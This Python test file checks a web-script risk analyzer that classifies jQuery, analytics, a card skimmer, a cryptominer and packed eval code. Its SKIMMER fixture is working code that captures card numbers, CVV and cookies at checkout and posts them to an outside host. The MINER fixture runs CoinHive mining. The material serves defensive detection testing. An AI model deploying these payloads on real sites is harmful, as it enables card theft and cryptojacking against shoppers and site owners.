"""Static Page Protect script analyzer: categories, behaviors and risk scores."""

import pytest
from app.services.page_protect_analyzer import (
    CATEGORIES,
    analyze_script,
    classify_origin,
    is_first_party,
    risk_level,
)

JQUERY = """/*! jQuery v3.7.1 | (c) OpenJS Foundation and other contributors | jquery.org/license */
!function(e,t){"use strict";"object"==typeof module&&"object"==typeof module.exports?module.exports=e.document?t(e,!0):function(e){return t(e)}:t(e)}("undefined"!=typeof window?window:this,function(C,e){
var t=[],r=Object.getPrototypeOf,s=t.slice;function m(e){return null!=e&&e===e.window}
C.fn=C.prototype={jquery:"3.7.1",constructor:C,length:0};C.ajax=function(u,o){var x=new XMLHttpRequest();x.open("GET",u);x.send();};
return C});
"""

GOOGLE_ANALYTICS = """(function(){var w=window,d=document;w.dataLayer=w.dataLayer||[];
function gtag(){dataLayer.push(arguments)}var c=d.cookie.match(/_ga=([^;]+)/);
navigator.sendBeacon("https://www.google-analytics.com/g/collect?v=2&tid=G-XXXX&cid="+(c?c[1]:""));
})();"""

SKIMMER = """var _0x3f2a=['value','querySelector','input[name*="card"]','https://cdn-stats-collector.ru/c'];
(function(){if(location.pathname.indexOf('checkout')<0)return;
document.addEventListener('submit',function(){
var cc=document.querySelector('input[name*="cardnumber"]').value;
var cvv=document.querySelector('input[name="cvv"]').value;
var data=btoa(JSON.stringify({cc:cc,cvv:cvv,c:document.cookie}));
fetch('https://cdn-stats-collector.ru/c',{method:'POST',body:data});
new Image().src='https://cdn-stats-collector.ru/p?d='+data;
});})();
setInterval(function(){debugger;},100);
"""

MINER = """var miner=new CoinHive.Anonymous('SITE_KEY',{throttle:0.3});miner.start();
var ws=new WebSocket('wss://pool.minexmr.com:4444');ws.send(JSON.stringify({method:'login',params:{algo:'cryptonight'}}));"""

PACKED_EVAL = (
    "eval(function(p,a,c,k,e,d){e=function(c){return c.toString(36)};"
    "if(!''.replace(/^/,String)){while(c--){d[c.toString(a)]=k[c]||c.toString(a)}"
    "k=[function(e){return d[e]}];e=function(){return'\\\\w+'};c=1};"
    "while(c--){if(k[c]){p=p.replace(new RegExp('\\\\b'+e(c)+'\\\\b','g'),k[c])}}return p}"
    "('0 1=2.3(\\'4\\');',5,5,'var|x|document|createElement|script'.split('|'),0,{}))"
)


def _ids(result):
    return {b.id for b in result.behaviors}


def test_jquery_is_low_risk_framework():
    r = analyze_script(JQUERY, url="https://code.jquery.com/jquery-3.7.1.min.js", resource_type="script")
    assert r.category == "framework"
    assert r.risk_level == "low" and r.score < 25
    assert r.critical_floor == 0
    assert r.vendor is True


def test_self_hosted_library_is_recognized_by_banner():
    r = analyze_script(JQUERY, url="https://assets.unknown-cdn.example/js/jquery.min.js", resource_type="script")
    assert r.category == "framework"
    assert r.risk_level == "low"
    banner = next(b for b in r.behaviors if b.id == "library_banner")
    assert banner.severity == "info" and "jQuery" in banner.label


def test_google_analytics_is_low_risk_analytics():
    r = analyze_script(
        GOOGLE_ANALYTICS, url="https://www.googletagmanager.com/gtag/js?id=G-XXXX", resource_type="script"
    )
    assert r.category in ("analytics", "tag_manager")
    assert r.risk_level == "low"
    assert {"cookie_access", "outbound_request"} <= _ids(r)


def test_skimmer_is_critical_and_suspicious():
    r = analyze_script(SKIMMER, url="https://cdn-stats-collector.ru/s.js", resource_type="script")
    assert r.category == "suspicious"
    assert r.risk_level == "critical" and r.score >= 85
    assert r.critical_floor >= 85
    ids = _ids(r)
    assert {"payment_field_targeting", "input_capture", "skimmer_pattern", "anti_debugging"} <= ids
    skim = next(b for b in r.behaviors if b.id == "skimmer_pattern")
    assert skim.severity == "critical"
    assert all(len(b.evidence) <= 160 for b in r.behaviors)


def test_cryptominer_is_critical():
    r = analyze_script(MINER, url="https://evil.example.net/m.js", resource_type="script")
    assert "cryptomining" in _ids(r)
    assert r.risk_level == "critical" and r.score >= 80


def test_known_bad_origin_floor():
    r = analyze_script("console.log('hello');", url="https://cdn.polyfill.io/v3/polyfill.min.js", resource_type="script")
    assert "known_bad_origin" in _ids(r)
    assert r.score >= 75 and r.risk_level == "critical"


def test_packed_eval_is_obfuscated_and_elevated():
    r = analyze_script(PACKED_EVAL, url="https://unknown.example.org/a.js", resource_type="script")
    ids = _ids(r)
    assert "dynamic_code_execution" in ids and "obfuscation" in ids
    assert r.risk_level in ("high", "critical")


def test_first_party_classification():
    hosts = {"shop.example.com", "*.example.com"}
    assert is_first_party("shop.example.com", hosts)
    assert is_first_party("static.example.com", hosts)
    assert not is_first_party("example.com.evil.net", hosts)
    r = analyze_script(
        "document.getElementById('x').textContent='hi';",
        url="https://static.example.com/app.js",
        resource_type="script",
        first_party_hosts=hosts,
    )
    assert r.category == "first_party" and r.risk_level == "low"


def test_signals_add_behaviors():
    base = analyze_script("var a=1;", url="https://x.example.org/a.js", resource_type="script")
    changed = analyze_script(
        "var a=1;",
        url="https://x.example.org/a.js",
        resource_type="script",
        signals={"hash_changed": True, "distinct_ips": 1},
    )
    assert {"content_changed", "rare_origin"} <= _ids(changed)
    assert changed.score > base.score


def test_empty_content_and_stylesheets():
    r = analyze_script(None, url="https://fonts.googleapis.com/css2?family=Inter", resource_type="style")
    assert r.category in CATEGORIES
    assert r.risk_level == "low"


def test_classify_origin_vendors():
    assert classify_origin("https://js.stripe.com/v3/", set()) == ("payment", True)
    assert classify_origin("https://www.google.com/recaptcha/api.js", set())[0] == "security"
    assert classify_origin("https://polyfill.io/v3/polyfill.min.js", set()) == ("suspicious", False)
    assert classify_origin("https://cdn.example.com/a.js", {"example.com"})[0] == "first_party"


@pytest.mark.parametrize(
    "score,level",
    [(0, "low"), (24, "low"), (25, "medium"), (49, "medium"), (50, "high"), (74, "high"), (75, "critical"), (100, "critical")],
)
def test_risk_level_bands(score, level):
    assert risk_level(score) == level
